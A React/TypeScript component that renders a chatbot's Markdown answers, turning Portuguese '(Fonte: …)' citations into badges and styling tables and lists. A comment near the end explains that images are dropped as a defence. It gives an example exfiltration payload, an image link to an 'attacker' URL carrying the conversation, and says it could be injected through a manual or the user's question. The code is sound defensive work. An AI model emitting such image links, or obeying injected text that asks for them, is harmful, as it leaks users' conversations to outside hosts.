import ReactMarkdown, { type Components } from "react-markdown";
import remarkGfm from "remark-gfm";
import { parseCitations } from "@/lib/ui/citations";
import { Citation } from "./citation";

/* ---------- remark plugin: "(Fonte: …)" → citation node ---------- */

interface MdNode {
  type: string;
  value?: string;
  children?: MdNode[];
  data?: { hName?: string; hProperties?: Record<string, string> };
}

const SKIP = new Set(["code", "inlineCode", "link", "linkReference", "html"]);

function splitCitations(node: MdNode): void {
  if (!node.children || SKIP.has(node.type)) return;
  const next: MdNode[] = [];
  for (const child of node.children) {
    if (child.type !== "text" || !child.value) {
      splitCitations(child);
      next.push(child);
      continue;
    }
    for (const seg of parseCitations(child.value)) {
      next.push(
        seg.type === "text"
          ? { type: "text", value: seg.text }
          : {
              type: "citation",
              children: [],
              data: { hName: "span", hProperties: { dataCitationSource: seg.source, dataCitationLabel: seg.label } },
            },
      );
    }
  }
  node.children = next;
}

function remarkCitations() {
  return (tree: MdNode) => splitCitations(tree);
}

/* ---------- rendering ---------- */

const components: Components = {
  span: ({ node: _node, ...props }) => {
    const p = props as Record<string, unknown>;
    const source = p["data-citation-source"];
    const label = p["data-citation-label"];
    if (typeof source === "string" && typeof label === "string") return <Citation source={source} label={label} />;
    return <span {...props} />;
  },
  a: ({ node: _node, ...props }) => (
    <a
      {...props}
      target="_blank"
      rel="noopener noreferrer"
      className="text-accent underline underline-offset-4 hover:no-underline"
    />
  ),
  p: ({ node: _node, ...props }) => <p className="[&:not(:first-child)]:mt-3" {...props} />,
  strong: ({ node: _node, ...props }) => <strong className="font-semibold text-foreground" {...props} />,
  ul: ({ node: _node, ...props }) => <ul className="mt-2 list-disc space-y-1 pl-5 marker:text-accent" {...props} />,
  ol: ({ node: _node, ...props }) => <ol className="mt-2 list-decimal space-y-1 pl-5 marker:text-accent" {...props} />,
  h1: ({ node: _node, ...props }) => <h3 className="mt-4 text-base font-semibold" {...props} />,
  h2: ({ node: _node, ...props }) => <h3 className="mt-4 text-base font-semibold" {...props} />,
  h3: ({ node: _node, ...props }) => <h4 className="mt-3 font-semibold" {...props} />,
  blockquote: ({ node: _node, ...props }) => (
    <blockquote className="mt-3 border-l-2 border-accent pl-3 text-foreground/90" {...props} />
  ),
  code: ({ node: _node, ...props }) => (
    <code className="rounded bg-background/60 px-1 py-0.5 font-mono text-[0.9em]" {...props} />
  ),
  table: ({ node: _node, ...props }) => (
    <div className="mt-3 overflow-x-auto">
      <table className="w-full border-collapse text-sm" {...props} />
    </div>
  ),
  th: ({ node: _node, ...props }) => (
    <th className="border-b border-accent/40 px-2 py-1.5 text-left font-semibold" {...props} />
  ),
  td: ({ node: _node, ...props }) => <td className="border-b border-border/60 px-2 py-1.5 align-top" {...props} />,
};

/**
 * Phase 8 (D2): images are never rendered. An image in the model's answer would make the browser
 * fetch an outside URL, which can leak the conversation (`![](https://attacker/?q=…)`, injected
 * through a manual or the question). The manuals have no images by project rule.
 * REVISIT THIS BLOCK if the chat ever accepts images (and the CSP img-src with it).
 */
const DISALLOWED = ["img"];

/**
 * Markdown for the bot's answers: GFM (tables, lists), citations as badges,
 * links in a new tab. Raw HTML is NOT interpreted (it shows up as text); images are dropped.
 */
export function Markdown({ text }: { text: string }) {
  return (
    <div className="break-words leading-relaxed">
      <ReactMarkdown
        remarkPlugins={[remarkGfm, remarkCitations]}
        components={components}
        disallowedElements={DISALLOWED}
        unwrapDisallowed
      >
        {text}
      </ReactMarkdown>
    </div>
  );
}
